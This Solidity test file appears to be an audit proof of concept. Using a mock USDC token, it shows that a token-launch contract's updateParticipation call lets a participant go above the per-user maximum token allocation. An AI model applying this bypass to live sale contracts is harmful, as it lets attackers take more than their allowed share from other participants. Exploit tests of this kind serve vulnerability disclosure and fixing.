// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract USDC6_184_L00_r1 {
    string public name = "USDC6";
    string public symbol = "USDC6";
    uint8 public decimals = 6;
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    constructor(uint256 supply) {
        balanceOf[msg.sender] = supply;
        totalSupply = supply;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        require(balanceOf[msg.sender] >= amount, "balance");
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        require(balanceOf[from] >= amount, "balance");
        require(allowance[from][msg.sender] >= amount, "allowance");
        allowance[from][msg.sender] -= amount;
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract Exploit_184_L00_r1 is ExhibitHarness {
    USDC6_184_L00_r1 internal usdc;
    address internal attacker = address(0xBEEF);
    bytes32 internal newParticipationId = keccak256("newpart");

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attacker);

        usdc = new USDC6_184_L00_r1(1_000_000 * 10 ** 6);
        usdc.transfer(attacker, 10_000 * 10 ** 6);

        _createGroup();
        _participate();
        _attack();
    }

    function _createGroup() private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 1 * 10 ** 6, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** launch.tokenDecimals(),
            minTokenAmountPerUser: 500 * 10 ** launch.tokenDecimals(),
            maxTokenAmountPerUser: 3000 * 10 ** launch.tokenDecimals(),
            status: LaunchGroupStatus.ACTIVE
        });

        vm.startPrank(manager);
        launch.createLaunchGroup(testLaunchGroupId, address(usdc), cfg, settings);
        vm.stopPrank();
    }

    function _participate() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: attacker,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(usdc),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        uint256 amt = _getCurrencyAmount(testLaunchGroupId, address(usdc), req.tokenAmount);

        vm.startPrank(attacker);
        usdc.approve(address(launch), amt);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _attack() private {
        UpdateParticipationRequest memory upd = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: testLaunchParticipationId,
            newLaunchParticipationId: newParticipationId,
            userId: testUserId,
            userAddress: attacker,
            tokenAmount: 5000 * 10 ** launch.tokenDecimals(),
            currency: address(usdc),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(upd));
        uint256 amt = _getCurrencyAmount(testLaunchGroupId, address(usdc), upd.tokenAmount);

        vm.startPrank(attacker);
        usdc.approve(address(launch), amt);
        vm.stopPrank();

        bytes memory data = abi.encodeWithSelector(Launch.updateParticipation.selector, upd, sig);
        vm.startPrank(attacker);
        bool ok = _bypass("updateParticipation above maxTokenAmountPerUser", address(launch), data);
        vm.stopPrank();
        assertTrue(ok, "bypass failed");

        ParticipationInfo memory info = launch.getParticipationInfo(newParticipationId);
        LaunchGroupSettings memory settings = launch.getLaunchGroupSettings(testLaunchGroupId);
        assertTrue(info.tokenAmount > settings.maxTokenAmountPerUser, "max not exceeded");
    }
}
